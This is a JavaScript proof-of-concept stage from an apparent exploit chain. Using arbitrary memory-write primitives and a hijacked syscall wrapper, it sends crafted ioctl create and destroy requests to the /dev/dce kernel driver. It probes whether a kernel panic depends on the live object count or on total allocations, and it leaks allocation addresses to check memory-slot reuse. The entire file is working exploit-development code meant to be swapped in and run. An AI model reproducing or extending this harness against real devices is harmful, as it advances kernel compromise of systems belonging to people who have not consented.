// Finding 6 — W1a-diagnostic 3: does the 18-create panic track LIVE COUNT or
// ALLOCATION COUNT? 17 creates are known safe and 18 panic, so this run keeps
// live count <= 17 while performing 19 creates total:
//
//   17 creates (ids 0x10..0x20)  -> 17 live
//   destroy 0x10                 -> 16 live
//   create 0x21                  -> 17 live  (18th allocation)
//   destroy 0x11                 -> 16 live
//   create 0x22                  -> 17 live  (19th allocation)
//
// Survives  => the limit is live count (and the late VAs show whether the freed
//              0x200 slot is reused: 0xc80004000 / 0xc80004200 = reuse).
// Panics    => the 18th allocation is fatal no matter what is freed
//              (cumulative counter / VA watermark), so every future harness must
//              stay within 17 *total* creates per fd.
//
// Swap over payload.js. Restore anything with: cp <file> payload.js.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
// O_RDWR (= 2) comes from core.js — do NOT redeclare (shared global scope).
const DCE_IOCTL = 0xc0588212;
const N_BASE = 17; // proven safe live count (18 panics)

let reuse = null;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function mk_arg(op, id) {
  const a = malloc(0x58);
  for (let i = 0; i < 0x58; i += 8) write64(a + i, 0); // _IOWR copies out; pre-zero
  write32(a + 0x00, op);
  write32(a + 0x04, id << 8); // flags/id word: id = (F>>8)&0x3f, gate tests 0x3000
  return a;
}

function poc_run() {
  const backing = native_context.stage.backing;
  const path = malloc(16);
  const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  // op 0 = create, 1 = destroy (byte-identical layout for both)
  const seq = [];
  for (let k = 0; k < N_BASE; k++) seq.push({ op: 0, id: 0x10 + k });
  seq.push({ op: 1, id: 0x10 });
  seq.push({ op: 0, id: 0x21 });
  seq.push({ op: 1, id: 0x11 });
  seq.push({ op: 0, id: 0x22 });

  const args = seq.map((e) => mk_arg(e.op, e.id));

  const open = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  open.socket = true;
  const calls = [open];
  for (const arg of args) {
    const c = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, arg]);
    c.fd = true;
    calls.push(c);
  }
  // slots: 0 getpid, 1 open, 2.. seq
  reuse = { seq, off: args.map((a) => a - backing) };
  return calls;
}

function reuse_q(off) {
  const lo = stage_view.getUint32(off, true);
  const hi = stage_view.getUint32(off + 4, true);
  return (BigInt(hi) << 32n) | BigInt(lo);
}

function poc_main() {
  if (!reuse) {
    beacon('REUSE', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  beacon('REUSE', `open=${slot(1)}`);
  flush_beacons();

  let live = 0;
  for (let i = 0; i < reuse.seq.length; i++) {
    const e = reuse.seq[i];
    const ret = slot(2 + i);
    live += e.op === 0 ? 1 : -1;
    let extra = '';
    if (e.op === 0) {
      extra = ` va=0x${reuse_q(reuse.off[i] + 0x08).toString(16)} size=0x${reuse_q(reuse.off[i] + 0x10).toString(16)}`;
    }
    beacon('REUSE', `i=${i} ${e.op === 0 ? 'create ' : 'destroy'} id=0x${e.id.toString(16)} ret=${ret} live=${live}${extra}`);
    flush_beacons();
  }
  beacon('REUSE', 'survived 19 creates (17 live max) -> live-count limit, see late VAs for slot reuse');
  flush_beacons();
}
